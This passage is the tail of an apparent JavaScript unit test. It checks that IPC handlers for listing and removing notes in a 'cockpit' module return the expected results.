    expect(await ipc.invoke('cockpit:notes', sender, 'a1')).toHaveLength(1);
    expect(await ipc.invoke('cockpit:notes', sender, 'b2')).toEqual([]);
    await ipc.invoke('cockpit:removeNote', sender, 'n1');
    expect(await ipc.invoke('cockpit:notes', sender, 'a1')).toEqual([]);
  });
});
